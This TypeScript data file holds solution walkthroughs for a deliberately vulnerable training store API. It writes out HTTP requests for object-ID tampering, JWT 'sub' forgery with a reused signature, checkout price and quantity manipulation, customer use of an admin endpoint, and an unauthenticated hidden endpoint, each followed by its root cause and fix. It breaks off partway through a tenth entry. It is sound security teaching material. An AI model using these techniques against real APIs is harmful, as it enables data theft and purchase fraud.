import {api07Walkthrough} from './Api07Walkthrough.js';
export type Solution={prerequisites:string[];steps:{title:string;explanation:string;request?:string;response?:string;expected:string}[];rootCause:string;remediation:string;afterFix:string};
export const solutions:Record<string,Solution>={
api01:{prerequisites:[],steps:[
{title:"Step 1. Authenticate as Alice",explanation:"Sign in to the store using Alice's demo credentials. Keep the access_token returned by the API for subsequent requests.",request:"POST /api/v1/auth/login HTTP/1.1\nContent-Type: application/json\n\n{\n  \"email\": \"alice@tech-store.com\",\n  \"password\": \"AliceDemo!2026\"\n}",response:"{\n  \"access_token\": \"<ALICE_TOKEN>\",\n  \"token_type\": \"Bearer\",\n  \"expires_in\": 3600,\n  \"user\": {\n    \"id\": 101,\n    \"email\": \"alice@tech-store.com\",\n    \"display_name\": \"Alice Morgan\",\n    \"role\": \"customer\"\n  }\n}",expected:"Alice receives a valid JWT. Her user.id is 101. The displayed token is a placeholder because its value is generated dynamically."},
{title:"Step 2. List Alice's orders",explanation:"Retrieve Alice's order history using the same endpoint as the storefront.",request:"GET /api/v1/orders HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"orders\": [\n    {\n      \"id\": 5001,\n      \"status\": \"confirmed\",\n      \"total\": \"29.00\",\n      \"created_at\": \"2026-01-01T00:00:00Z\"\n    }\n  ]\n}",expected:"With the initial lab data, Alice's order history contains order 5001."},
{title:"Step 3. View the details of your own order",explanation:"Open order 5001 from Alice's order history to establish the legitimate behavior of the order-detail endpoint.",request:"GET /api/v1/orders/5001 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"order\": {\n    \"id\": 5001,\n    \"customer_id\": 101,\n    \"status\": \"confirmed\",\n    \"total\": \"29.00\",\n    \"created_at\": \"2026-01-01T00:00:00Z\",\n    \"items\": [\n      {\n        \"id\": 1,\n        \"product_id\": 1002,\n        \"quantity\": 1,\n        \"name\": \"Wireless Mouse\",\n        \"price\": \"29.00\"\n      }\n    ]\n  }\n}",expected:"Order 5001 belongs to customer 101, matching the authenticated user."},
{title:"Step 4. Access another customer's order",explanation:"Keep Alice's JWT unchanged and modify only the order identifier, from 5001 to 5002. Check whether a consecutive order exists and who owns it.",request:"GET /api/v1/orders/5002 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"order\": {\n    \"id\": 5002,\n    \"customer_id\": 102,\n    \"status\": \"confirmed\",\n    \"total\": \"229.00\",\n    \"created_at\": \"2026-01-01T00:00:00Z\",\n    \"items\": [\n      {\n        \"id\": 2,\n        \"product_id\": 1003,\n        \"quantity\": 1,\n        \"name\": \"27-inch Monitor\",\n        \"price\": \"229.00\"\n      }\n    ]\n  }\n}",expected:"Order 5002 belongs to customer 102, but the server returns its details to user 101. This demonstrates BOLA."}],rootCause:"The server authenticates the caller when returning order details, but the database lookup uses only the order id and fails to compare it with the authenticated user's customer_id.",remediation:"Enforce object-level authorization on every order lookup: match both the requested order id and authenticated customer_id; return HTTP 403 or 404 when the customer does not own the order or lacks access.",afterFix:"With Alice's JWT, GET /api/v1/orders/5002 must return HTTP 403 or 404, while GET /api/v1/orders/5001 must still return her own order."},
api02:{prerequisites:[],steps:[
{title:"Paso 1. Obtener el JWT de Alice",explanation:"Inicia sesión con las credenciales de Alice y conserva el JWT real que recibes en access_token. Los tokens ilustrativos del paso 3 no sustituyen este token.",request:"POST /api/v1/auth/login HTTP/1.1\nContent-Type: application/json\n\n{\n  \"email\": \"alice@tech-store.com\",\n  \"password\": \"AliceDemo!2026\"\n}",response:"{\n  \"access_token\": \"<ALICE_TOKEN>\",\n  \"token_type\": \"Bearer\",\n  \"expires_in\": 3600,\n  \"user\": {\n    \"id\": 101,\n    \"email\": \"alice@tech-store.com\",\n    \"display_name\": \"Alice Morgan\",\n    \"role\": \"customer\"\n  }\n}",expected:"Se obtiene un token firmado para la identidad 101."},
{title:"Paso 2. Consultar el historial legítimo",explanation:"Con el JWT intacto, consulta los pedidos desde el endpoint que utiliza la tienda.",request:"GET /api/v1/orders HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"orders\": [\n    {\n      \"id\": 5001,\n      \"status\": \"confirmed\",\n      \"total\": \"29.00\",\n      \"created_at\": \"2026-01-01T00:00:00Z\"\n    }\n  ]\n}",expected:"La respuesta contiene los pedidos de Alice, incluido el 5001 en el estado inicial."},
{title:"Paso 3. Decodificar, modificar y volver a codificar el JWT",explanation:"Abre en Burp Suite Repeater la solicitud del paso 2 e inspecciona el JWT con JWT Editor. Opcionalmente utiliza https://jwt.io/ para visualizar su estructura, sin compartir tokens reales ni claves privadas. En la pestaña de edición de JWT, cambia únicamente sub de \"101\" a \"102\", conserva los demás claims y aplica el cambio al token codificado de la solicitud. NO utilices Sign ni generes una firma nueva. Si la extensión no conserva la firma original, reconstruye manualmente HEADER_ORIGINAL.BASE64URL(PAYLOAD_MODIFICADO).FIRMA_ORIGINAL usando el segundo segmento recodificado en Base64URL sin padding. Comprueba en la solicitud HTTP que solo cambió el segmento central del JWT. Los valores completos siguientes son ejemplos ilustrativos con una clave ficticia, no tokens válidos de la tienda; usa el JWT recién emitido por el laboratorio.",request:"EJEMPLO DIDÁCTICO — NO ENVIAR A LA TIENDA\n\nJWT original:\neyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDEiLCJyb2xlIjoiY3VzdG9tZXIiLCJpc3MiOiJzdXBlci1pbnNlY3VyZS10ZWNoLXN0b3JlIiwiYXVkIjoidGVjaC1zdG9yZS1hcGkiLCJpYXQiOjE3OTU4OTI0MDAsImV4cCI6MTc5NTg5NjAwMH0.kKwEY3yemlQqX5q3M38-rE26q8E71P5VxO-hjR6PfMg\n\nHeader decodificado:\n{\n  \"alg\": \"HS256\",\n  \"typ\": \"JWT\"\n}\n\nPayload original decodificado:\n{\n  \"sub\": \"101\",\n  \"role\": \"customer\",\n  \"iss\": \"super-insecure-tech-store\",\n  \"aud\": \"tech-store-api\",\n  \"iat\": 1795892400,\n  \"exp\": 1795896000\n}\n\nPayload modificado:\n{\n  \"sub\": \"102\",\n  \"role\": \"customer\",\n  \"iss\": \"super-insecure-tech-store\",\n  \"aud\": \"tech-store-api\",\n  \"iat\": 1795892400,\n  \"exp\": 1795896000\n}\n\nJWT recodificado con la FIRMA ORIGINAL (sin volver a firmar):\neyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDIiLCJyb2xlIjoiY3VzdG9tZXIiLCJpc3MiOiJzdXBlci1pbnNlY3VyZS10ZWNoLXN0b3JlIiwiYXVkIjoidGVjaC1zdG9yZS1hcGkiLCJpYXQiOjE3OTU4OTI0MDAsImV4cCI6MTc5NTg5NjAwMH0.kKwEY3yemlQqX5q3M38-rE26q8E71P5VxO-hjR6PfMg\n\nPara la práctica: reemplaza en la petición Authorization: Bearer <ALICE_TOKEN>\npor Authorization: Bearer <MODIFIED_JWT> construido a partir del token real.",expected:"El nuevo JWT de prueba tiene sub=102 y conserva el mismo primer y tercer segmento que el JWT de Alice. Como cambió el payload, la firma original ya no es válida. El token ilustrativo puede estar vencido y nunca debe usarse para probar la API."},
{title:"Paso 4. Consultar los pedidos con el token manipulado",explanation:"Envía el JWT modificado al endpoint de historial que realmente utiliza la tienda.",request:"GET /api/v1/orders HTTP/1.1\nAuthorization: Bearer <MODIFIED_JWT>",response:"{\n  \"orders\": [\n    {\n      \"id\": 5002,\n      \"status\": \"confirmed\",\n      \"total\": \"229.00\",\n      \"created_at\": \"2026-01-01T00:00:00Z\"\n    }\n  ]\n}",expected:"La API devuelve HTTP 200 y muestra el pedido 5002 de Bob pese a que la firma JWT es inválida."},
{title:"Paso 5. Contrastar con un endpoint protegido",explanation:"Envía exactamente el mismo JWT manipulado a la consulta de perfil para comparar la validación de autenticación.",request:"GET /api/v1/account HTTP/1.1\nAuthorization: Bearer <MODIFIED_JWT>",response:"{\n  \"error\": \"Unauthorized\"\n}",expected:"La API devuelve HTTP 401. La diferencia confirma que el fallo está en la validación de JWT del historial de pedidos."}],rootCause:"El endpoint real GET /api/v1/orders decodifica los claims del JWT sin verificar su firma, por lo que acepta un sub falsificado. Otros endpoints, como /api/v1/account, sí verifican la firma.",remediation:"Usar el mismo verificador criptográfico del JWT en GET /api/v1/orders y todos los endpoints protegidos, validando firma, issuer, audience y vigencia.",afterFix:"Un JWT con payload alterado y firma inválida debe devolver HTTP 401 en GET /api/v1/orders. Con un JWT válido de Alice, la tienda debe continuar mostrando únicamente sus pedidos."},
api03:{prerequisites:[],steps:[
{title:"Paso 1. Consultar el carrito de Alice",explanation:"Inicia sesión como Alice y consulta su carrito. Con los datos iniciales, contiene una unidad del USB-C Hub (producto 1001), cuyo precio autorizado es USD 39.00. La respuesta muestra el objeto completo en el estado inicial del laboratorio.",request:"GET /api/v1/cart HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"cart\": {\n    \"items\": [\n      {\n        \"id\": 8001,\n        \"product_id\": 1001,\n        \"name\": \"USB-C Hub\",\n        \"quantity\": 1,\n        \"stock\": 15,\n        \"is_limited_edition\": 0,\n        \"max_per_customer\": null,\n        \"price\": \"39.00\"\n      }\n    ],\n    \"total\": \"39.00\"\n  }\n}",expected:"El carrito pertenece a Alice, contiene el producto 1001 con cantidad 1 y precio 39.00, y el total es USD 39.00."},
{title:"Paso 2. Interceptar la solicitud de checkout",explanation:"Selecciona el método de pago de Alice y captura la solicitud de checkout con Burp Suite. En el estado inicial, el método de pago de demostración es 1; compruébalo en la interfaz o mediante GET /api/v1/account/payment-methods antes de enviar la compra. Envía esta solicitud a Repeater sin completar aún la compra desde el navegador. Si tu carrito tiene otros artículos, mantén sus identificadores y cantidades reales.",request:"POST /api/v1/cart/checkout HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"payment_method_id\": 1,\n  \"items\": [\n    {\n      \"product_id\": 1001,\n      \"quantity\": 1\n    }\n  ]\n}",expected:"La solicitud legítima identifica el producto y su cantidad, pero no autoriza al cliente a definir el precio. La compra permanece sin confirmar hasta enviar la solicitud."},
{title:"Paso 3. Manipular el precio durante el checkout",explanation:"En Burp Suite Repeater, agrega solamente price: 0.01 al artículo del checkout, sin cambiar product_id ni quantity. Envía la solicitud una sola vez: un checkout satisfactorio registra el pedido, descuenta el stock y vacía el carrito. El pedido 5003 mostrado es el esperado con los datos iniciales; en otras instalaciones, utiliza el order_id devuelto.",request:"POST /api/v1/cart/checkout HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"payment_method_id\": 1,\n  \"items\": [\n    {\n      \"product_id\": 1001,\n      \"quantity\": 1,\n      \"price\": 0.01\n    }\n  ]\n}",response:"{\n  \"order_id\": 5003,\n  \"status\": \"confirmed\",\n  \"items\": [\n    {\n      \"product_id\": 1001,\n      \"name\": \"USB-C Hub\",\n      \"quantity\": 1,\n      \"price\": \"0.01\",\n      \"subtotal\": \"0.01\"\n    }\n  ],\n  \"total\": \"0.01\",\n  \"payment\": {\n    \"brand\": \"Visa\",\n    \"last4\": \"4242\",\n    \"status\": \"simulated\"\n  }\n}",expected:"HTTP 201. La API utiliza el precio proporcionado por Alice y confirma una compra por USD 0.01 en lugar del precio legítimo de USD 39.00."},
{title:"Paso 4. Verificar el pedido registrado",explanation:"Consulta los detalles del pedido confirmado usando el order_id obtenido en el paso anterior. La fecha de creación es dinámica; <CREATED_AT> representa el valor ISO 8601 que devuelve el servidor. Los identificadores de pedidos y líneas pueden variar si la base de datos ya contiene compras.",request:"GET /api/v1/orders/5003 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"order\": {\n    \"id\": 5003,\n    \"customer_id\": 101,\n    \"status\": \"confirmed\",\n    \"total\": \"0.01\",\n    \"created_at\": \"<CREATED_AT>\",\n    \"items\": [\n      {\n        \"id\": 3,\n        \"product_id\": 1001,\n        \"quantity\": 1,\n        \"name\": \"USB-C Hub\",\n        \"price\": \"0.01\"\n      }\n    ]\n  }\n}",expected:"El servidor devuelve el pedido de Alice y su artículo con precio 0.01, confirmando que la manipulación se almacenó en la base de datos y no solo en la respuesta del checkout."}],rootCause:"POST /api/v1/cart/checkout acepta la propiedad price enviada por el cliente dentro de items y utiliza ese valor para calcular y almacenar el importe de la compra. El cliente obtiene control de una propiedad sensible que debería permanecer bajo la autoridad del servidor.",remediation:"Rechazar las propiedades no permitidas en el esquema de checkout y calcular los precios y totales exclusivamente con datos confiables del servidor. Nunca aceptar el precio unitario suministrado por el cliente.",afterFix:"Al enviar price: 0.01, el checkout debe rechazar la propiedad o ignorarla y calcular USD 39.00 para el producto 1001. Una compra legítima sin esa propiedad debe mantener su funcionamiento."},
api04:{
  "prerequisites": [
    "Isolated training environment on port 8090",
    "Shop Admin credentials and Burp Repeater",
    "Resource Monitor at /monitor; record response time and bytes"
  ],
  "steps": [
    {
      "title": "Step 1. Authenticate and establish the resource baseline",
      "explanation": "Sign in as Shop Admin. Open /monitor in the admin interface and observe CPU, RAM and latency before generating additional traffic. The metrics are live and vary by host.",
      "request": "POST /api/v1/auth/login HTTP/1.1\nContent-Type: application/json\n\n{\"email\":\"admin@tech-store.com\",\"password\":\"AdminDemo!2026\"}\n\nGET /api/v1/admin/monitor/metrics HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"cpu\":2.5,\"ram\":48.2,\"latency\":7}",
      "expected": "HTTP 200 with numeric cpu, ram and latency readings (illustrative numbers shown). Record the actual baseline values; do not treat these example measurements as guarantees."
    },
    {
      "title": "Step 2. Measure a normal catalog request",
      "explanation": "Request the default-sized catalog page in Burp Repeater. Record response duration and size and compare them with the monitor readings.",
      "request": "GET /api/v1/products?limit=10 HTTP/1.1",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"status\":200,\"total\":40000,\"limit\":10,\"offset\":0,\"has_more\":true,\"diagnostics\":{\"latency_ms\":1}}",
      "expected": "HTTP 200 with 10 products and total 40000 in the reset lab. The JSON excerpt omits product records; latency_ms is illustrative. Note elapsed time and bytes before expanding the request."
    },
    {
      "title": "Step 3. Increase the allowed response size",
      "explanation": "Change only the pagination limit in the same request from 10 to 1000; do not simultaneously increase concurrency. Compare results to the baseline.",
      "request": "GET /api/v1/products?limit=1000 HTTP/1.1",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"status\":200,\"total\":40000,\"limit\":1000,\"offset\":0,\"has_more\":true,\"diagnostics\":{\"latency_ms\":5}}",
      "expected": "HTTP 200 with 1000 product records. The excerpt omits products and shows an illustrative latency. The larger response documents unbounded client-controlled page size, not necessarily resource exhaustion."
    },
    {
      "title": "Step 4. Observe the search workload and compare metrics",
      "explanation": "Run a product search with a large page size, then optionally repeat it in a small batch of up to four parallel requests. Compare actual response time, bytes, CPU, RAM and latency before/during/after the batch. Stop after capturing sufficient evidence.",
      "request": "GET /api/v1/products/search?q=keyboard&limit=1000 HTTP/1.1\n\nGET /api/v1/admin/monitor/metrics HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>",
      "expected": "Search responds HTTP 200, and monitoring shows the actual cost of the requests. Report any observed change; increased resource usage or slowdown is environment-dependent and must not be invented."
    }
  ],
  "rootCause": "Catalog listing and search accept very large client-supplied page sizes and search workloads without a strict server-enforced resource budget.",
  "remediation": "Enforce a maximum page size, query cost and execution time budgets, appropriate request throttling and resource monitoring.",
  "afterFix": "A request above the page-size cap must be rejected (e.g., HTTP 422) or bounded to an explicit documented maximum. Controlled repeated search requests must remain within defined resource and rate limits."
},
api05:{
  "prerequisites": [
    "Shop Admin and Alice demo credentials",
    "Burp Repeater; reset the lab to restore seeded stock if necessary",
    "Product 1000 (Mechanical Keyboard)"
  ],
  "steps": [
    {
      "title": "Step 1. Read the product and establish its original stock",
      "explanation": "Sign in as Alice to obtain <ALICE_TOKEN>. Retrieve product 1000 and record the current stock; the reset database starts with stock 20.",
      "request": "GET /api/v1/products/1000 HTTP/1.1",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":1000,\"name\":\"Mechanical Keyboard\",\"stock\":20,\"price\":\"89.00\"}}",
      "expected": "HTTP 200. Product 1000 has stock 20 immediately after Reset Lab Data; the response excerpt shows the relevant fields only."
    },
    {
      "title": "Step 2. Identify the privileged inventory operation",
      "explanation": "Sign in as Shop Admin and navigate to Products Management. Capture the request the editor uses to update stock and send it to Burp Repeater, without committing the admin change. Compare the role required for product management with Alice’s customer role.",
      "request": "PATCH /api/v1/products/1000 HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>\nContent-Type: application/json\n\n{\"stock\":50}",
      "expected": "The management UI uses PATCH /api/v1/products/1000 to edit inventory. The example illustrates a legitimate administrator request; do not send it before reproducing the customer-only bypass."
    },
    {
      "title": "Step 3. Repeat the administrative operation with Alice’s JWT",
      "explanation": "Keep the same HTTP method, path and JSON body but replace the Authorization value with Alice’s unmodified customer token.",
      "request": "PATCH /api/v1/products/1000 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\"stock\":50}",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":1000,\"name\":\"Mechanical Keyboard\",\"stock\":50,\"price\":\"89.00\"}}",
      "expected": "HTTP 200 instead of HTTP 403. The product-update endpoint checks for a valid login but does not enforce the administrator role."
    },
    {
      "title": "Step 4. Verify the unauthorized inventory change",
      "explanation": "Retrieve the product without privileged credentials and compare its stock to the baseline from Step 1.",
      "request": "GET /api/v1/products/1000 HTTP/1.1",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":1000,\"name\":\"Mechanical Keyboard\",\"stock\":50,\"price\":\"89.00\"}}",
      "expected": "The persisted stock changes from 20 to 50 despite the update coming from a customer. The examples show relevant response fields only."
    }
  ],
  "rootCause": "The product PATCH handler validates the JWT but passes authenticated customer identities to the inventory-update operation without an administrator role check.",
  "remediation": "Enforce function-level authorization in the API handler and operation layer; reject non-administrators before applying any database update.",
  "afterFix": "Using Alice’s JWT, PATCH /api/v1/products/1000 with {\"stock\":50} must return HTTP 403, and a subsequent GET must show the stock unchanged. A real Shop Admin must still be able to update inventory."
},
api06:{"prerequisites":["JWT de Alice (customer) y Burp Suite Repeater","Producto 1006 sin compras previas de Alice y con stock disponible","Vaciar el carrito de Alice de otros productos antes de interceptar el checkout; usar Reset Lab Data si corresponde"],"steps":[{"title":"Paso 1. Comprobar la restricción de compra","explanation":"Inicia sesión como Alice y consulta el producto 1006 (Limited Edition Keyboard). Antes de repetir la prueba, utiliza Reset Lab Data si Alice ya compró el artículo; la base inicial tiene 5 unidades disponibles y el límite es una por cliente.","request":"GET /api/v1/products/1006 HTTP/1.1","response":"{\n  \"product\": {\n    \"id\": 1006,\n    \"name\": \"Limited Edition Keyboard\",\n    \"description\": \"Limited to one per customer\",\n    \"price\": \"149.00\",\n    \"stock\": 5,\n    \"is_limited_edition\": 1,\n    \"max_per_customer\": 1\n  }\n}","expected":"HTTP 200. El producto es de edición limitada y max_per_customer vale 1. La respuesta de ejemplo muestra los campos relevantes; la API también puede devolver image_path."},{"title":"Paso 2. Verificar el control del carrito y preparar el checkout","explanation":"Con el carrito de Alice vacío, intenta añadir 2 unidades y observa que el backend aplica el límite. Después añade solamente 1 unidad, abre el carrito y selecciona su método de pago. Si el carrito contiene el USB-C Hub precargado, retíralo antes de esta prueba para aislar el producto 1006.","request":"POST /api/v1/cart/items HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"product_id\": 1006,\n  \"quantity\": 2\n}\n\nHTTP/1.1 422 Unprocessable Content\n\n{\n  \"error\": \"Limited edition purchase limit\"\n}\n\nPOST /api/v1/cart/items HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"product_id\": 1006,\n  \"quantity\": 1\n}","expected":"El intento con quantity: 2 devuelve HTTP 422; el intento con quantity: 1 devuelve HTTP 200 y deja una unidad en el carrito. No se ha realizado ninguna compra todavía."},{"title":"Paso 3. Manipular la cantidad durante el checkout","explanation":"En el carrito, selecciona el método de pago y pulsa el botón de confirmar compra con Burp Suite Intercept habilitado. La solicitud legítima contiene quantity: 1. Envíala a Repeater y modifica únicamente items[0].quantity a 2. No completes primero la solicitud legítima: el checkout confirma el pedido, descuenta existencias y vacía el carrito. El identificador de método de pago 1 corresponde a los datos iniciales de Alice; si cambió, consulta GET /api/v1/account/payment-methods.","request":"POST /api/v1/cart/checkout HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"payment_method_id\": 1,\n  \"items\": [\n    {\n      \"product_id\": 1006,\n      \"quantity\": 2\n    }\n  ]\n}","response":"{\n  \"order_id\": 5003,\n  \"status\": \"confirmed\",\n  \"items\": [\n    {\n      \"product_id\": 1006,\n      \"name\": \"Limited Edition Keyboard\",\n      \"quantity\": 2,\n      \"price\": \"149.00\",\n      \"subtotal\": \"298.00\"\n    }\n  ],\n  \"total\": \"298.00\",\n  \"payment\": {\n    \"brand\": \"Visa\",\n    \"last4\": \"4242\",\n    \"status\": \"simulated\"\n  }\n}","expected":"HTTP 201. Con la base de datos inicial, el pedido 5003 registra dos unidades y un total de USD 298.00. El order_id puede variar. La validación del límite utilizó la cantidad 1 almacenada en el carrito, pero el pedido utilizó la cantidad 2 enviada en el body."},{"title":"Paso 4. Verificar el límite superado en el historial","explanation":"Con el JWT original de Alice, consulta el contador de compras de ediciones limitadas. Compara el valor adquirido con el límite max_per_customer del paso 1. También puedes consultar GET /api/v1/orders/<ORDER_ID> con el identificador devuelto en el checkout.","request":"GET /api/v1/account/limited-purchases HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>","response":"{\n  \"purchases\": [\n    {\n      \"product_id\": 1006,\n      \"purchased\": 2\n    }\n  ]\n}","expected":"HTTP 200. purchased: 2 confirma que Alice adquirió dos unidades del producto 1006 a pesar del límite comercial de una unidad por cliente."}],"rootCause":"El checkout valida el límite por cliente con la cantidad del carrito almacenado en SQLite, pero después utiliza items[].quantity del body para crear el pedido y descontar stock. Para artículos de edición limitada, la cantidad modificada solo se compara con el stock y unos límites generales, sin volver a verificar max_per_customer usando la cantidad efectiva.","remediation":"Usar exclusivamente cantidades autorizadas del carrito del servidor, o validar de nuevo la cantidad efectiva enviada por el cliente contra el historial y max_per_customer dentro de la transacción del checkout. Mantener las validaciones de stock y el bloqueo del carrito. Evitar confiar en otros campos sensibles como price (API03).","afterFix":"El checkout debe rechazar con HTTP 409 o 422 cualquier quantity que haga superar max_per_customer; no debe generar un pedido ni descontar stock. Una compra legítima de una unidad debe seguir funcionando."},
api07:api07Walkthrough,
api08:{
  "prerequisites": [
    "Alice customer JWT from the demo login",
    "Order-details API and Burp Repeater",
    "Seeded order 5001 or another valid order"
  ],
  "steps": [
    {
      "title": "Step 1. Authenticate as Alice",
      "explanation": "Sign in using Alice’s demo account and copy the current access_token. This token is required: the vulnerable endpoint is not accessible without authentication.",
      "request": "POST /api/v1/auth/login HTTP/1.1\nContent-Type: application/json\n\n{\"email\":\"alice@tech-store.com\",\"password\":\"AliceDemo!2026\"}",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"access_token\":\"<ALICE_TOKEN>\",\"token_type\":\"Bearer\",\"expires_in\":3600}",
      "expected": "Alice receives a valid JWT. The response excerpt omits the user object and replaces the actual dynamic JWT with a placeholder."
    },
    {
      "title": "Step 2. Confirm legitimate order-detail behavior",
      "explanation": "With Alice’s JWT, request a real order ID before modifying the input. In the initial data order 5001 belongs to Alice.",
      "request": "GET /api/v1/orders/5001 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"order\":{\"id\":5001,\"customer_id\":101,\"status\":\"confirmed\",\"total\":\"29.00\"}}",
      "expected": "HTTP 200 and Alice’s order details. The excerpt omits the creation timestamp and items array; this is the normal baseline."
    },
    {
      "title": "Step 3. Trigger verbose error diagnostics with a simple ID",
      "explanation": "In Burp Repeater, replace only the numeric order identifier with abc; keep Alice’s JWT unchanged.",
      "request": "GET /api/v1/orders/abc HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",
      "response": "HTTP/1.1 500 Internal Server Error\nContent-Type: application/json\n\n{\"error\":\"Database query failed\",\"detail\":\"<DATABASE_EXCEPTION>\",\"stack\":\"<RUNTIME_STACK_TRACE>\",\"query\":\"SELECT id,customer_id,total_cents FROM orders WHERE id = ? AND (\",\"source\":\"apps/api/src/api8.ts\",\"parameter\":\"abc\"}",
      "expected": "HTTP 500 rather than a minimal 400. The response includes a database exception, SQL text, stack trace and internal path. The detail and stack placeholders stand for environment-dependent strings."
    },
    {
      "title": "Step 4. Confirm the information disclosure",
      "explanation": "Inspect each returned JSON field and identify database table/column names from query, internal source filename from source, and server execution details from stack. This is verbose error disclosure; it does not demonstrate SQL injection.",
      "request": "GET /api/v1/orders/abc HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",
      "expected": "The same malformed request reproducibly exposes internal diagnostics to an ordinary authenticated customer. The client should not receive SQL, stack traces or source paths."
    }
  ],
  "rootCause": "When an authenticated caller supplies an invalid order ID, the intentionally vulnerable handler executes an invalid database query and serializes the resulting exception, SQL and stack trace into the HTTP response.",
  "remediation": "Validate order IDs at the API boundary and return generic HTTP 400 errors. Log technical exception details internally without exposing query strings, stack traces or source code paths to clients.",
  "afterFix": "GET /api/v1/orders/abc with a valid Alice JWT must return HTTP 400 and a minimal body such as {\"error\":\"Invalid order ID\"}, with no query, stack, source or detail fields. Valid IDs must still work."
},
api09:{
  "prerequisites": [
    "Super Insecure Tech Store storefront at /shop",
    "Chrome DevTools Sources, a JavaScript Beautifier, and Burp Repeater",
    "No login required to access the vulnerable alternative route"
  ],
  "steps": [
    {
      "title": "Step 1. Discover the alternative orders API in JavaScript",
      "explanation": "Open /shop, press F12, and locate the main bundle under Sources > /assets/ (index-<hash>.js). Pretty-print it or use a JavaScript Beautifier. Search for the general keyword orders, then inspect the discovered API references; do not search for a path you have not yet learned.",
      "request": "JavaScript source search: orders",
      "response": "orders: \"/api/v1/orders\",\nordersV2: \"/api/v2/orders-test\"",
      "expected": "The bundle references both the supported /api/v1/orders route and the undocumented /api/v2/orders-test route. The snippet represents the relevant source reference; bundling may rename local variables."
    },
    {
      "title": "Step 2. Confirm the documented endpoint requires authentication",
      "explanation": "In Burp Repeater, call the primary orders API without an Authorization header.",
      "request": "GET /api/v1/orders HTTP/1.1\nHost: 10.10.10.10:8090",
      "response": "HTTP/1.1 401 Unauthorized\nContent-Type: application/json\n\n{\"error\":\"Unauthorized\"}",
      "expected": "HTTP 401. The supported customer order-history API requires a token."
    },
    {
      "title": "Step 3. Call the undocumented version without a token",
      "explanation": "Change the path to the v2 endpoint found in JavaScript. Do not include Authorization or a session cookie.",
      "request": "GET /api/v2/orders-test HTTP/1.1\nHost: 10.10.10.10:8090",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"orders\":[{\"id\":5002,\"customer_id\":102,\"status\":\"confirmed\",\"total\":\"229.00\",\"created_at\":\"2026-01-01T00:00:00Z\",\"customer\":{\"id\":102,\"name\":\"Bob Wilson\",\"email\":\"bob@tech-store.com\"},\"items\":[{\"product_id\":1003,\"name\":\"27-inch Monitor\",\"quantity\":1,\"unit_price\":\"229.00\",\"subtotal\":\"229.00\"}],\"payment\":null},{\"id\":5001,\"customer_id\":101,\"status\":\"confirmed\",\"total\":\"29.00\",\"created_at\":\"2026-01-01T00:00:00Z\",\"customer\":{\"id\":101,\"name\":\"Alice Morgan\",\"email\":\"alice@tech-store.com\"},\"items\":[{\"product_id\":1002,\"name\":\"Wireless Mouse\",\"quantity\":1,\"unit_price\":\"29.00\",\"subtotal\":\"29.00\"}],\"payment\":null}]}",
      "expected": "HTTP 200 without authentication. In the reset lab the response includes Alice and Bob’s orders; if further purchases exist, the same array includes every stored order, newest first."
    },
    {
      "title": "Step 4. Verify excessive information and lack of inventory control",
      "explanation": "Inspect customer, items and payment for records belonging to different customer_id values. Compare this response to the protected v1 listing. For newly paid orders, payment contains only fictional masked metadata; seeded orders have payment:null.",
      "request": "GET /api/v2/orders-test HTTP/1.1\nHost: 10.10.10.10:8090",
      "expected": "The unmanaged endpoint leaks all customers’ order histories, names, emails, purchased items, quantities, prices and any available masked payment brand/last4/status. It is absent from the official Swagger API inventory."
    }
  ],
  "rootCause": "A published experimental v2 endpoint is missing from the managed API inventory, requires no authentication or customer-level authorization, and returns all orders with unnecessary customer and purchase details.",
  "remediation": "Inventory all API versions and published endpoints. Retire obsolete/experimental routes; otherwise apply consistent JWT verification, customer-scoped authorization and data minimization.",
  "afterFix": "GET /api/v2/orders-test without an Authorization header must return HTTP 404 if retired or HTTP 401 if protected. A retained route must return only orders the authenticated customer can access, omitting unnecessary personal/payment metadata."
},
api10:{
  "prerequisites": [
    "Reset Lab Data if supplier product 1101 was already modified",
    "Meridian Supply demo portal on port 8091 (admin/admin)",
    "Shop Admin login and Integrations panel on port 8090",
    "Product Wireless Headphones: supplier SUP-1002, store ID 1101"
  ],
  "steps": [
    {
      "title": "Step 1. Insert HTML into the supplier description",
      "explanation": "Open http://10.10.10.10:8091/supplier/login and sign in as admin/admin. Locate Wireless Headphones, replace only its description with the proof-of-concept HTML and save; keep price at 79.99. You can inspect the equivalent PATCH from the supplier portal in Burp.",
